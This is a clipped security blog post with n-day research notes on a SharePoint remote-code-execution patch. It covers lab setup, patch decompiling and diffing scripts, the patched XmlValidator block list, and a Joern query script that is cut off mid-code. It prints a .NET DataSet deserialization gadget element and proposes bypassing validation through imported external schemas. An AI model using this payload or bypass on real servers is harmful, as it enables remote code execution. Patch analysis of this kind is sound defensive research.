---
title: LIGHT
source: https://adepts.of0x.cc/SharePoint-RCE-KB50002870/
source_host: adepts.of0x.cc
clip_date: 2026-12-22T04:22:25+08:00
trace_id: 1d9a270a-bab7-4d51-a84f-e30a3515ff08
content_hash: 03811b88f58a287ced6cd3b08ec19cc8ee92e0e1a5c0850bb45ac3d0b5dad79a
status: synced
tags: []
series: null
feed_source: Adepts of 0xCC·漏洞/IoT
ai_summary: null
ai_summary_style: null
images_status:
  total: 4
  succeeded: 4
  failed_urls: []
notion_page_id: 43d75244-d011-81e7-a378-c72db79da846
ioc:
  cves:
    - CVE-2025-49704
    - CVE-2025-49706
    - CVE-2026-40365
  cwes: []
  hashes: []
  domains: []
  tools: []
  techniques: []
---

Dear Fell **owl** ship, today’s homily is about is an old write-up that I wrote months ago when I started to learn a bit about old SharePoint vulnerabilities. Please, take a seat and listen to the story.

## Prayers at the foot of the Altar a.k.a. disclaimer

***First of all: I wrote everything below this line months ago, so when you read “last week” and similars… it means N-months ago plus a week.***

*This patch fixed some vulnerabilities, betweeen them there are stuff like CVE-2026-40365 (Microsoft SharePoint Server Remote Code Execution). I’m not sure if what I exploit here is this CVE or other addressed in the same patch.*

*One important thing: these are just my notes sorted after achieving a working PoC for my setup. My knowledge about SharePoint and.NET deserialization exploits is close to zero, I just started to analyze/play with old exploits last week until I felt comfortable to try to tear down this patch. So, **take everything I write here with a pinch of salt**, probably I’m wrong in some stuff in this post (e.g. technical terms or reasons why something happens). So, don’t trust this blindly (**and feel free to correct me so I can learn!**).*

*Also, obviously, I am writing here just the stuff that worked: the rabbitholes I followed to dead ends are not included:D*

## Initial setup

The first thing I needed to start playing is creating and configuring a lab. In my case I have a box with 64Gb RAM that I use to build labs using [Ludus](https://docs.ludus.cloud/). I asked Codex to create the config file and the roles, but it took 2 days of back and forth to get a painless automagic deployable environment.

This was my infra:

```bash
+------------+----------+-------+-------------+
| PROXMOX ID | VM NAME  | POWER |     IP      |
+------------+----------+-------+-------------+
|    101     | P-router |  On   | 10.2.10.254 |
|    107     | P-dc01   |  On   | 10.2.10.10  |
|    108     | P-sql01  |  On   | 10.2.10.20  |
|    109     | P-sp01   |  On   | 10.2.10.30  |
+------------+----------+-------+-------------+
```

In this case I installed SharePoint 2019, but you can ask Codex to adapt it to Subscription if you need it.

The best resource I found about how to face the patch analysis of.NET applications was from the article [The 401 That Fooled Me - N-Day Review of CVE-2025-49706 in SharePoint](https://y4nush.com/posts/the-401-that-fooled-me-n-day-review-of-cve-2025-49706-in-sharepoint/). Following the tutorial, the first thing we need is to do is to patch and compile IlSpy to remove noise that would make impossible to identify the changes between versions.

Once we have IlSpy compiled, we can automatize the decompilation using a simple Python script (I just adapted the one from the post) that would use 7-zip + IlSpy to decompile all the files from the patches (KBs).

```python
#!/usr/bin/env python3

import argparse
import os
import subprocess
import sys
import xml.etree.ElementTree as ET

# Change this with your locations
extract_tool = "C:\\Program Files\\7-Zip\\7z.exe"
decompiler_tool = "C:\\Users\\sp_setup\\Downloads\\ilspy-patched-main\\ilspy-patched-main\\ICSharpCode.ILSpyCmd\\bin\\Debug\\net10.0\\ilspycmd.exe"

def extract_dlls(patch, output):
    print("[*] Starting to extract the patch contents")

    msp_extract_command = [
        extract_tool,
        'x',
        patch,
        'sts-x-none.msp',
        '-o' + output,
        '-y',
        '-bd'
    ]

    try:
        result = subprocess.run(msp_extract_command, check=True, capture_output=True, text=True)
        print("\t[+] MSP file extracted!")
    except subprocess.CalledProcessError as e:
        print("[!] Error!:")
        print(e.stderr)
        exit(-2)

    msp_path =  os.path.join(output, "sts-x-none.msp")
    cab_extract_command = [
        extract_tool,
        'x',
        msp_path,
        'PATCH_CAB',
        '-o' + output,
        '-y',
        '-bd'
    ]

    try:
        result = subprocess.run(cab_extract_command, check=True, capture_output=True, text=True)
        os.remove(msp_path)
        print("\t[*] CAB file extracted!")
    except subprocess.CalledProcessError as e:
        print("[!] Error!:")
        print(e.stderr)
        exit(-2)
    
    dll_path = os.path.join(output, "dll")
    os.makedirs(dll_path)
    dll_extract_command = [
        extract_tool,
        'x',
        os.path.join(output, "PATCH_CAB"),
        '*.dll',
        '-o' + dll_path,
        '-y',
        '-bd'
    ]

    try:
        result = subprocess.run(dll_extract_command, check=True, capture_output=True, text=True)
        os.remove(os.path.join(output, "PATCH_CAB"))
        print("\t[*] DLLs extracted!")
    except subprocess.CalledProcessError as e:
        print("[!] Error!:")
        print(e.stderr)
        exit(-2)

def decompile(output):
    os.makedirs(os.path.join(output, "cs"), exist_ok=True)
    print("[*] Starting to decompile DLLs")

    dll_path = os.path.join(output, "dll")
    dll_files = [
        os.path.join(dll_path, f)
        for f in os.listdir(dll_path)
        if f.lower().endswith(".dll")
        and os.path.isfile(os.path.join(dll_path, f))
    ]

    total = len(dll_files)
    print(f"\t[*] Identified {total} DLLs")
    successful = 0
    for dll in dll_files:
        try:
            decompile_cmd = [
                decompiler_tool,
                "-p",
                "--nested-directories",
                "-o",
                os.path.join(output, "cs"),
                dll
            ]

            subprocess.run(
                decompile_cmd,
                check=True,
                capture_output=True,
                text=True
            )
            successful += 1
            print(f"\r\t[*] Decompiled {successful} of {total}", end="", flush=True)
        except subprocess.CalledProcessError as e:
            print(f"\r\t[*] Decompiled {successful} of {total}", end="", flush=True)
    print()  

def merge(output):
    loc = os.path.join(output, "cs")
    print("[*] Generating merged .csproj...")
    csproj_path = os.path.join(loc, "MergedProject.csproj")
    cs_files = []
    for root, _, files in os.walk(loc):
        for file in files:
            if file.endswith(".cs"):
                rel_path = os.path.relpath(os.path.join(root, file), loc)
                cs_files.append(rel_path.replace("\\", "/"))
    
    project = ET.Element("Project", Sdk="Microsoft.NET.Sdk")
    
    prop_group = ET.SubElement(project, "PropertyGroup")
    ET.SubElement(prop_group, "TargetFramework").text = "net48"
    ET.SubElement(prop_group, "AllowUnsafeBlocks").text = "true"
    
    item_group = ET.SubElement(project, "ItemGroup")
    for cs_file in sorted(set(cs_files)):
        ET.SubElement(item_group, "Compile", Include=cs_file)
    
    tree = ET.ElementTree(project)
    tree.write(csproj_path, encoding="utf-8", xml_declaration=True)

def main():
    print("\n\n\t\t\t-=[ Patch2cs Helper ]=-\n\n")
    
    parser = argparse.ArgumentParser(add_help=True, description="Simple wrapper around 7-zip and IlSpy")
    parser.add_argument("-oldkb", action="store", help="Old KB location")
    parser.add_argument("-newkb", action="store", help="New KB location")
    parser.add_argument("-outputdir", action="store", help="Output dir to create")
    options = parser.parse_args()
    
    if not options.oldkb or not options.newkb or not options.outputdir:
        print("[!] Error! You missed a parameter!\n")
        exit(-1)

    os.makedirs(os.path.join(os.getcwd(), options.outputdir))
    newoutput = os.path.join(os.getcwd(), options.outputdir + "\\newkb")
    os.makedirs(newoutput)
    print("=========[Extracting new KB data]=>")
    extract_dlls(options.newkb, newoutput)
    decompile(newoutput)
    merge(newoutput)
    oldoutput = os.path.join(os.getcwd(), options.outputdir + "\\oldkb")
    os.makedirs(oldoutput)
    print("=========[Extracting old KB data]=>")
    extract_dlls(options.oldkb, oldoutput)
    decompile(oldoutput)
    merge(oldoutput)
    
if __name__ == "__main__":
    main()
```

Now we should have two folders (newkb and oldkb) that contains the DLLs and the CSs. Next step is to load them (each `cs` folder) in [WinMerge](https://winmerge.org/downloads/?lang=es).

![WinMerge window](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/9f2a7c1fba8ddc3c.png)

WinMerge window.

Then click `View` -> unset `Show Identical Items`. And click `Tools` -> `Customize Columns..` -> Set `Differences`. This should give us a list of the differences plus the amount of diffences in each file. In my case:

![Highlighted differences between patches](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/b1b600c2a75c01b0.png)

Highlighted differences between patches.

The last piece I needed to put for this setup was getting debugging capabilities. Best way to read the code is to load it in Visual Studio. The script we used to decompile the files also generates a `MergeProject` that can be opened directly with Visual Studio to load all the.cs files.

For dynamic analysis I used [dnSpyEx](https://github.com/dnSpyEx/dnSpy/releases). Before running it you would need to execute this PowerShell script in SharePoint VM in oder to disable optimizations and be able to inspect local values when debugging (the script is verbatim from the article I linked previously):

```powershell
Write-Host "Setting system-wide environment variables..." -ForegroundColor Green

$regPath = "HKLM:\SYSTEM\CurrentControlSet\Control\Session Manager\Environment"

Set-ItemProperty -Path $regPath -Name "COMPLUS_ZAPDISABLE" -Value "1" -Force
Set-ItemProperty -Path $regPath -Name "COMPLUS_ReadyToRun" -Value "0" -Force

$signature = @"
[DllImport("user32.dll", SetLastError=true)]
public static extern IntPtr SendMessageTimeout(IntPtr hWnd, int Msg, IntPtr wParam, string lParam,
    int fuFlags, int uTimeout, out IntPtr lpdwResult);
"@
Add-Type -MemberDefinition $signature -Name 'WinAPI' -Namespace 'Env'

[Env.WinAPI]::SendMessageTimeout([IntPtr]0xffff, 0x1A, [IntPtr]0, "Environment", 0x2, 5000, [ref]([IntPtr]::Zero)) | Out-Null

Write-Host "Environment variables set for all users." -ForegroundColor Cyan

$targetDir = "C:\Windows\Microsoft.NET\assembly\GAC_MSIL"
$iniContent = @"
[.NET Framework Debugging Control]
GenerateTrackingInfo=1
AllowOptimize=0
"@

Write-Host "Creating .ini files for all DLLs in $targetDir..." -ForegroundColor Green

Get-ChildItem -Path $targetDir -Recurse -Filter *.dll | ForEach-Object {
    $dll = $_
    $iniPath = Join-Path $dll.DirectoryName "$($dll.BaseName).ini"

    try {
        $bytes = [System.Text.Encoding]::ASCII.GetBytes($iniContent)
        [System.IO.File]::WriteAllBytes($iniPath, $bytes)
        Write-Host "$iniPath created" -ForegroundColor Gray
    } catch {
        Write-Host "Failed for $($dll.FullName): $_" -ForegroundColor Red
    }
}

Write-Host "`nDone. Reboot or restart services (e.g., IIS) to apply changes." -ForegroundColor Yellow
```

Open dnSpyEx and remove all the loaded assemblies. Then you can click `Debug` –> `Attach` and attach to the SharePoint process.

That’s all, you are ready to research!

Once I configured everything, I updated all to reach previous KB (kb5002854). Then I decompiled the files and diffed them (as explained in the guide). Also I fed [`joern`](https://github.com/joernio/joern) with it all the assemblies that looked relevant when debugging (after decompiling them I built a CPG called `sharepoint-big.bin` with `/opt/joern/joern-cli/csharpsrc2cpg -J-Xmx40G Microsoft --output sharepoint-big.bin`.

## Identify vulnerability

When diffing I found the following interesting files (I annotate the number of changes):

-   `SPAutoSerializingObjects.cs` => 28
-   `SPMobileUtility.cs` => 13
-   `ToolPane.cs` => 6 (there are previous vulnerabilities related to this like [ToolShell](https://securelist.com/toolshell-explained/117045/))
-   `EditingPageParser.cs` => 24
-   `XmlValidator` => 6 (related to exploitation too [CVE-2025-49704](https://securelist.com/toolshell-explained/117045/)) After trying to understand the changes, and how they could be exploited, I noticed that the “easiest” (under my point of view, probably biased because I played with ToolShell just a few days before) starting point to find something jusicy was `XmlValidator`.

The additions to the file are almost self-explanatory:

```php
	private readonly Dictionary<string, HashSet<string>> _blockedElements = new Dictionary<string, HashSet<string>>(StringComparer.OrdinalIgnoreCase) { 
	{
		"http://www.w3.org/2001/XMLSchema",
		new HashSet<string>(StringComparer.OrdinalIgnoreCase) { "import", "include", "redefine", "override" }
	} };

	private readonly Dictionary<string, HashSet<string>> _blockedAttributes = new Dictionary<string, HashSet<string>>(StringComparer.OrdinalIgnoreCase)
	{
		{
			"http://www.w3.org/2001/XMLSchema",
			new HashSet<string>(StringComparer.OrdinalIgnoreCase) { "schemaLocation" }
		},
		{
			"http://www.w3.org/2001/XMLSchema-instance",
			new HashSet<string>(StringComparer.OrdinalIgnoreCase) { "schemaLocation", "noNamespaceSchemaLocation" }
		}
	};
//(...)
	private bool IsAllowedElement(XElement element)
	{
		string localName = element.Name.LocalName;
		string namespaceName = element.Name.NamespaceName;
		if (_blockedElements.TryGetValue(namespaceName, out var value))
		{
			return !value.Contains(localName);
		}
		return true;
	}

	private bool IsAllowedAttribute(XAttribute attribute)
	{
		string localName = attribute.Name.LocalName;
		string namespaceName = attribute.Name.NamespaceName;
		if (_blockedAttributes.TryGetValue(namespaceName, out var value))
		{
			return !value.Contains(localName);
		}
		return true;
	}
//(...)
	private void ValidateElementIsAllowed(XElement element)
	{
		if (!IsAllowedElement(element))
		{
			ThrowInvalidElementException(element);
		}
	}

	private void ValidateAttributesAreAllowed(XElement element)
	{
		foreach (XAttribute item in element.Attributes())
		{
			if (!IsAllowedAttribute(item))
			{
				ThrowInvalidAttributeException(element, item);
			}
		}
	}
//(...)
	}

	private void ThrowInvalidElementException(XElement element)
	{
		ULS.SendTraceTag(503623948u, ULSCat.msoulscat_WSS_General, ULSTraceLevel.Unexpected, "Found dangerous XML element: '{0}' in namespace '{1}'.", element.Name.LocalName, element.Name.NamespaceName);
		throw new InvalidOperationException(string.Format(CultureInfo.InvariantCulture, "The element '{0}' is forbidden.", new object[1] { element.Name.LocalName }));
	}

	private void ThrowInvalidAttributeException(XElement element, XAttribute attribute)
	{
		ULS.SendTraceTag(503623947u, ULSCat.msoulscat_WSS_General, ULSTraceLevel.Unexpected, "Found dangerous XML element: '{0}' with attribute: '{1}' in namespace '{2}'.", element.Name.LocalName, attribute.Name.LocalName, attribute.Name.NamespaceName);
		throw new InvalidOperationException(string.Format(CultureInfo.InvariantCulture, "The element '{0}' attribute '{1}' is forbidden.", new object[2]
		{
			element.Name.LocalName,
			attribute.Name.LocalName
		}));	
```

Basically now `XmlValidator` checks for `import` / `include` and similar stuff in XML Schema Definitions (XSD).

In the end, ToolShell exploits were based on payloads that leverages `Microsoft.PerformancePoint.Scorecards.Client.ExcelDataSet` control to achieve remote code execution via `DataSet` gadget (as explained [here](https://srcincite.io/blog/2020/07/20/sharepoint-and-pwn-remote-code-execution-against-sharepoint-server-abusing-dataset.html)). These payloads contains an XML with an element which allows to execute arbitrary methods with the help of the ExpandedWrapper technique (so we can call `LosFormatter.Deserialize` later with our payload):

```xml
<xs:element name="pwn" msdata:DataType="System.Collections.Generic.List`1[[System.Data.Services.Internal.ExpandedWrapper`2[[System.Web.UI.LosFormatter, System.Web, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b03f5f7f11d50a3a],[System.Windows.Data.ObjectDataProvider, PresentationFramework, Version=4.0.0.0, Culture=neutral, PublicKeyToken=31bf3856ad364e35]], System.Data.Services, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089]]" type="xs:anyType"/>
```

So, seeing the patch my educated guess was that this kind of payloads can be repurpose to hide the “dangerous” element in a remote location and import it using `<xs:import...` and similars (https://learn.microsoft.com/es-es/dotnet/standard/data/xml/including-or-importing-xml-schemas) because only the “main” xml is analyzed for unsafe controls and that’s why Microsoft blocked all ways to import external XSD.

## Finding a code path to reach the vulnerable sink

Because I am a noob at SharePoint stuff I had not clue about how to accesss `ExcelDataSet.get_DataTable()` from an external endpoint that I could reach via HTTP. Probably is something obvious and the surface is well-known, but I had zero idea so I had the stupid idea of using `joern` to identify all the potential flows from an HTTP endpoint (I started with SOAP WebMethods) to this sink. I asked Codex to built a `joern` script to do this exact task. And it gave me this monstruosity (tbh probably I could just ask Codex to do the search but I wanted to have an script that I could edit in the future for similar searches):

```scala
import io.shiftleft.codepropertygraph.generated.nodes.{Call, Method}
import scala.collection.mutable
import java.util.regex.Pattern
import java.io.{File, PrintWriter}

// Single-seed backward traversal.
//
// The only application-specific starting point is:
//   Microsoft.PerformancePoint.Scorecards.ExcelDataSet.get_DataTable(...)
//
//
// Non-resolved relationships are generic and labelled in the output:
//   accessor-use             property use derived from the seed getter
//   hierarchy-dispatch       exact signature through a base/interface type
//   static-qualified         qualified call to a static target
//   owner-qualified-instance call through Owner.Singleton.Method syntax
//   interface-forwarder-body forwarding delegate omitted from CALL nodes
//   exact-method-ref         generated delegate back to its enclosing method
locally {

case class IncomingEdge(
  caller: Method,
  call: Option[Call],
  evidence: String
)

case class CallPath(
  methods: List[Method],
  edges: List[IncomingEdge]
) {
  def head: Method = methods.head

  def contains(method: Method): Boolean =
    methods.exists(existing => methodKey(existing) == methodKey(method))
}

// A CPG assembled from overlapping source roots can contain the same method
// more than once under different filenames. fullName is the semantic identity;
// location is used only when no useful fullName exists.
def methodKey(method: Method): String =
  if (
    method.fullName != null &&
    method.fullName.nonEmpty &&
    method.fullName != "<empty>"
  ) {
    method.fullName
  } else {
    s"${method.filename}:${method.lineNumber.getOrElse(-1)}:${method.name}"
  }

def fullNameWithoutSignature(method: Method): String =
  method.fullName.takeWhile(_ != ':')

def ownerFromMethodFullName(method: Method): String =
  fullNameWithoutSignature(method)
    .split("\\.")
    .dropRight(1)
    .mkString(".")

def ownerType(method: Method): String = {
  val astOwner = method.astParentFullName

  if (
    astOwner != null &&
    astOwner.nonEmpty &&
    astOwner != "<empty>"
  ) {
    astOwner
  } else {
    ownerFromMethodFullName(method)
  }
}

def ownerShortName(method: Method): String =
  ownerType(method)
    .split("\\.")
    .lastOption
    .getOrElse("")

def signatureSuffix(method: Method): String = {
  val separator = method.fullName.indexOf(':')

  if (separator >= 0) {
    method.fullName.substring(separator)
  } else {
    ":" + method.signature
  }
}

def isWebMethod(method: Method): Boolean = {
  val annotationNames =
    method.annotation.name.l.mkString(" ")

  val annotationFullNames =
    method.annotation.fullName.l.mkString(" ")

  annotationNames.matches("(?is).*WebMethod(Attribute)?.*") ||
    annotationFullNames.matches("(?is).*WebMethod(Attribute)?.*") ||
    method.code.matches("(?s).*\\[.*WebMethod.*\\].*")
}

def isStaticMethod(method: Method): Boolean =
  method.modifier.exists(modifier => modifier.modifierType == "STATIC") ||
    method.code
      .linesIterator
      .take(1)
      .mkString
      .matches("(?s).*\\bstatic\\b.*")

// Type hierarchy is read once from the CPG. No type names are supplied here.
// Decompiled C# may record one parent as a full name and the next one only as
// a short name. Resolve those short names against TYPE_DECL nodes already in
// the CPG, preferring candidates with the longest common namespace prefix.
val allTypeDeclarations =
  cpg.typeDecl.l

case class MethodOwnerEvidence(
  owner: String,
  shortName: String,
  filename: String
)

val methodOwnerEvidence =
  cpg.method
    .l
    .map(method => {
      val owner = ownerFromMethodFullName(method)

      MethodOwnerEvidence(
        owner = owner,
        shortName = owner.split("\\.").lastOption.getOrElse(owner),
        filename = method.filename
      )
    })
    .filter(evidence =>
      evidence.owner.nonEmpty &&
        evidence.owner != "<empty>"
    )
    .distinct

val semanticOwnerNames =
  methodOwnerEvidence
    .map(_.owner)
    .distinct

val namespacesByFilename: Map[String, List[String]] =
  cpg.namespaceBlock
    .l
    .groupBy(_.filename)
    .map { case (filename, namespaceBlocks) =>
      val names =
        namespaceBlocks
          .map(_.fullName)
          .filter(namespaceName =>
            namespaceName != null &&
              namespaceName.nonEmpty &&
              namespaceName != "<empty>" &&
              namespaceName != "<global>"
          )
          .distinct

      (filename, names)
    }

val namespaceDerivedTypeNames =
  allTypeDeclarations.flatMap(declaration => {
    val shortName =
      if (
        declaration.name != null &&
        declaration.name.nonEmpty &&
        declaration.name != "<empty>"
      ) {
        declaration.name
      } else {
        declaration.fullName.split("\\.").lastOption.getOrElse("")
      }

    namespacesByFilename
      .getOrElse(declaration.filename, Nil)
      .map(namespaceName => namespaceName + "." + shortName)
  })
    .filter(_.nonEmpty)
    .distinct

val allTypeNames =
  (
    allTypeDeclarations.map(_.fullName) ++
      semanticOwnerNames ++
      namespaceDerivedTypeNames
  )
    .filter(typeName =>
      typeName != null &&
        typeName.nonEmpty &&
        typeName != "<empty>"
    )
    .distinct

def commonPrefixLength(left: String, right: String): Int =
  left
    .split("\\.")
    .zip(right.split("\\."))
    .takeWhile { case (leftPart, rightPart) => leftPart == rightPart }
    .size

def canonicalTypeNames(rawTypeName: String, childTypeName: String): List[String] = {
  if (
    rawTypeName == null ||
    rawTypeName.isEmpty ||
    rawTypeName == "<empty>"
  ) {
    Nil
  } else if (rawTypeName.contains(".") && allTypeNames.contains(rawTypeName)) {
    List(rawTypeName)
  } else {
    val suffixMatches =
      allTypeNames.filter(candidate =>
        candidate == rawTypeName ||
          candidate.endsWith("." + rawTypeName)
      )

    if (suffixMatches.isEmpty) {
      // Keep unresolved full names because calls may still use them even when
      // the corresponding TYPE_DECL is external to this CPG.
      List(rawTypeName)
    } else {
      val scored =
        suffixMatches.map(candidate =>
          (candidate, commonPrefixLength(candidate, childTypeName))
        )

      val bestScore = scored.map(_._2).max

      scored
        .filter(_._2 == bestScore)
        .map(_._1)
        .distinct
    }
  }
}

// A TYPE_DECL may itself have only a short fullName. Recover aliases for that
// declaration from methods in the same source file whose declaring owner ends
// with the TYPE_DECL's name.
def declarationAliases(declaration: io.shiftleft.codepropertygraph.generated.nodes.TypeDecl): List[String] = {
  val rawName = declaration.fullName
  val shortName =
    if (
      declaration.name != null &&
      declaration.name.nonEmpty &&
      declaration.name != "<empty>"
    ) {
      declaration.name
    } else {
      rawName.split("\\.").lastOption.getOrElse(rawName)
    }

  val matchingOwners =
    methodOwnerEvidence.filter(evidence => evidence.shortName == shortName)

  val sameFileOwners =
    matchingOwners
      .filter(evidence => evidence.filename == declaration.filename)
      .map(_.owner)
      .distinct

  val inferredOwners =
    if (sameFileOwners.nonEmpty) {
      sameFileOwners
    } else {
      matchingOwners.map(_.owner).distinct
    }

  val namespaceOwners =
    namespacesByFilename
      .getOrElse(declaration.filename, Nil)
      .map(namespaceName => namespaceName + "." + shortName)

  val astParentOwner = {
    val parent = declaration.astParentFullName

    if (
      parent != null &&
      parent.nonEmpty &&
      parent != "<empty>" &&
      parent != "<global>" &&
      !parent.endsWith("." + shortName)
    ) {
      List(parent + "." + shortName)
    } else {
      Nil
    }
  }

  (
    List(rawName) ++
      inferredOwners ++
      namespaceOwners ++
      astParentOwner
  )
    .filter(name => name != null && name.nonEmpty && name != "<empty>")
    .distinct
}

val directParentsByType: Map[String, List[String]] =
  allTypeDeclarations
    .flatMap(declaration =>
      declarationAliases(declaration).map(alias => {
        val parents =
          declaration.inheritsFromTypeFullName
            .flatMap(parent => canonicalTypeNames(parent, alias))
            .distinct

        (alias, parents)
      })
    )
    .groupBy(_._1)
    .map { case (alias, entries) =>
      (
        alias,
        entries.flatMap(_._2).distinct
      )
    }

def transitiveSupertypes(typeName: String): List[String] = {
  val seen = mutable.LinkedHashSet.empty[String]
  val queue = mutable.Queue.empty[(String, Int)]
  val maxHierarchyDepth = 20

  directParentsByType
    .getOrElse(typeName, Nil)
    .foreach(parent => queue.enqueue((parent, 1)))

  while (queue.nonEmpty) {
    val (current, depth) = queue.dequeue()

    if (!seen.contains(current) && depth <= maxHierarchyDepth) {
      seen += current

      directParentsByType
        .getOrElse(current, Nil)
        .foreach(parent => queue.enqueue((parent, depth + 1)))
    }
  }

  seen.toList
}

def resolvedIncomingEdges(target: Method): List[IncomingEdge] =
  target.callIn
    .l
    .map(call => IncomingEdge(call.method, Some(call), "resolved"))
    .distinctBy(edge =>
      (
        methodKey(edge.caller),
        edge.call.flatMap(_.lineNumber)
      )
    )

// Find calls whose resolved owner is either the target's declaring type or one
// of its base/interface declarations. This also recovers calls whose rendered
// parameter types differ between short and fully-qualified forms.
def hierarchyDispatchEdges(target: Method): List[IncomingEdge] = {
  val dispatchOwners =
    (ownerType(target) :: transitiveSupertypes(ownerType(target))).distinct
  val suffix = signatureSuffix(target)
  val expectedArguments =
    target.parameter.l.count(parameter => parameter.index > 0)

  if (dispatchOwners.isEmpty) {
    Nil
  } else {
    cpg.call
      .filter(call =>
        call.name == target.name &&
          call.argument.l.count(argument => argument.argumentIndex > 0) == expectedArguments &&
          dispatchOwners.exists(supertype =>
            {
              val ownerAndName =
                supertype + "." + target.name + ":"

              val exactRenderedSignature =
                call.methodFullName.startsWith(ownerAndName) &&
                  call.methodFullName.endsWith(suffix)
                  
              val ownerAndArity =
                call.methodFullName.startsWith(ownerAndName)

              exactRenderedSignature || ownerAndArity
            }
          )
      )
      .l
      .map(call =>
        IncomingEdge(
          call.method,
          Some(call),
          "hierarchy-dispatch"
        )
      )
      .distinctBy(edge =>
        (
          methodKey(edge.caller),
          edge.call.flatMap(_.lineNumber)
        )
      )
  }
}

// Used only for static targets that the frontend did not resolve. Owner,
// method name, and arity are all derived from the current target method.
def staticQualifiedEdges(target: Method): List[IncomingEdge] = {
  val owner = ownerShortName(target)
  val expectedArguments =
    target.parameter.l.count(parameter => parameter.index > 0)

  if (owner.isEmpty || !isStaticMethod(target)) {
    Nil
  } else {
    cpg.call
      .filter(call =>
        call.name == target.name &&
          call.argument.l.count(argument => argument.argumentIndex > 0) == expectedArguments &&
          (
            call.code.contains(owner + "." + target.name) ||
              call.code.contains(owner + "::" + target.name)
          )
      )
      .l
      .map(call =>
        IncomingEdge(
          call.method,
          Some(call),
          "static-qualified"
        )
      )
      .distinctBy(edge =>
        (
          methodKey(edge.caller),
          edge.call.flatMap(_.lineNumber)
        )
      )
  }
}

// Some decompiled singleton calls are not resolved even though their syntax
// retains the declaring type, for example Owner.Singleton.Method(...). Owner,
// method name, and arity are derived from the current target. Requiring two
// qualified member accesses avoids the earlier ambiguity of Property.Method.
def ownerQualifiedInstanceEdges(target: Method): List[IncomingEdge] = {
  val owner = ownerShortName(target)
  val expectedArguments =
    target.parameter.l.count(parameter => parameter.index > 0)

  if (owner.isEmpty || isStaticMethod(target)) {
    Nil
  } else {
    val qualifiedPattern =
      "(?s).*\\b" +
        Pattern.quote(owner) +
        "\\s*\\.\\s*[A-Za-z_$][A-Za-z0-9_$]*" +
        "\\s*\\.\\s*" +
        Pattern.quote(target.name) +
        "\\s*\\(.*"

    cpg.call
      .filter(call =>
        call.name == target.name &&
          call.argument.l.count(argument => argument.argumentIndex > 0) == expectedArguments &&
          call.code.matches(qualifiedPattern)
      )
      .l
      .map(call =>
        IncomingEdge(
          call.method,
          Some(call),
          "owner-qualified-instance"
        )
      )
      .distinctBy(edge =>
        (
          methodKey(edge.caller),
          edge.call.flatMap(_.lineNumber)
        )
      )
  }
}

// Some frontend versions retain an anonymous WCF/channel delegate in
// METHOD.code but emit neither its inner CALL nor a usable generated method.
// Recover only the narrow forwarding pattern where:
//   - the target owner implements an interface found in the CPG;
//   - that interface declares the same method name and arity;
//   - the candidate enclosing method has the same name and arity;
//   - its body names that discovered interface and invokes .Method(...).

def interfaceForwarderBodyEdges(target: Method): List[IncomingEdge] = {
  val expectedArguments =
    target.parameter.l.count(parameter => parameter.index > 0)

  val declaredInterfaces =
    transitiveSupertypes(ownerType(target))
      .filter(interfaceName =>
        cpg.method
          .filter(method =>
            ownerType(method) == interfaceName &&
              method.name == target.name &&
              method.parameter.l.count(parameter => parameter.index > 0) == expectedArguments
          )
          .nonEmpty
      )

  if (declaredInterfaces.isEmpty) {
    Nil
  } else {
    val invocationPattern =
      "(?s).*\\.\\s*" +
        Pattern.quote(target.name) +
        "\\s*\\(.*"

    cpg.method
      .filter(candidate =>
        methodKey(candidate) != methodKey(target) &&
          candidate.name == target.name &&
          candidate.parameter.l.count(parameter => parameter.index > 0) == expectedArguments &&
          candidate.code.matches(invocationPattern) &&
          declaredInterfaces.exists(interfaceName => {
            val shortName =
              interfaceName.split("\\.").lastOption.getOrElse(interfaceName)

            shortName.nonEmpty && candidate.code.contains(shortName)
          })
      )
      .l
      .map(candidate =>
        IncomingEdge(
          candidate,
          None,
          "interface-forwarder-body"
        )
      )
      .distinctBy(edge => methodKey(edge.caller))
      .take(100)
  }
}

// Generated anonymous-delegate method -> enclosing method. The relation uses
// the METHOD_REF's exact methodFullName rather than textual method matching.
def exactMethodRefEdges(target: Method): List[IncomingEdge] =
  cpg.methodRef
    .filter(methodRef => methodRef.methodFullName == target.fullName)
    .l
    .map(methodRef =>
      IncomingEdge(
        methodRef.method,
        None,
        "exact-method-ref"
      )
    )
    .distinctBy(edge => methodKey(edge.caller))

// Derive a property-use edge from the getter itself. For get_X on type T, a
// candidate must contain an identifier whose CPG type is T and source syntax
// receiver.X. If typed evidence is absent, use a narrower fallback requiring
// both T's short name and .X in the same method body.
//
// This function never contains the property name, owner name, or caller name.
def accessorUseEdges(target: Method): List[IncomingEdge] = {
  if (!target.name.startsWith("get_")) {
    Nil
  } else {
    val propertyName = target.name.stripPrefix("get_")
    val declaringType = ownerType(target)
    val declaringShortName = ownerShortName(target)

    val typedCallers =
      cpg.method
        .filter(method => methodKey(method) != methodKey(target))
        .filter(method =>
          method.ast.isIdentifier
            .filter(identifier => identifier.typeFullName == declaringType)
            .l
            .map(_.name)
            .distinct
            .exists(receiverName =>
              receiverName.nonEmpty &&
                method.code.matches(
                  "(?s).*\\b" +
                    Pattern.quote(receiverName) +
                    "\\s*\\.\\s*" +
                    Pattern.quote(propertyName) +
                    "\\b.*"
                )
            )
        )
        .l
        .distinctBy(methodKey)

    val selected =
      if (typedCallers.nonEmpty) {
        typedCallers.map(method => (method, "accessor-use-typed"))
      } else {
        cpg.method
          .filter(method => methodKey(method) != methodKey(target))
          .filter(method =>
            declaringShortName.nonEmpty &&
              method.code.contains(declaringShortName) &&
              method.code.matches(
                "(?s).*\\.\\s*" +
                  Pattern.quote(propertyName) +
                  "\\b.*"
              )
          )
          .l
          .distinctBy(methodKey)
          .map(method => (method, "accessor-use-syntactic"))
      }

    selected
      .take(200)
      .map { case (method, evidence) =>
        IncomingEdge(method, None, evidence)
      }
  }
}

// The one application-specific seed allowed by this query.
val targets =
  cpg.method
    .filter(method =>
      method.name == "get_DataTable" &&
        ownerType(method) == "Microsoft.PerformancePoint.Scorecards.ExcelDataSet"
    )
    .l
    .distinctBy(methodKey)

val targetKeys = targets.map(methodKey).toSet

val resultsFile =
  new File("joern_exceldataset_get_datatable_flows.txt")

val savedResultLines =
  mutable.ArrayBuffer.empty[String]

def emitResult(line: String = ""): Unit = {
  println(line)
  savedResultLines += line
}

savedResultLines += "STARTING GETTER"
targets.foreach(target =>
  savedResultLines += (
    s"  ${target.fullName} at " +
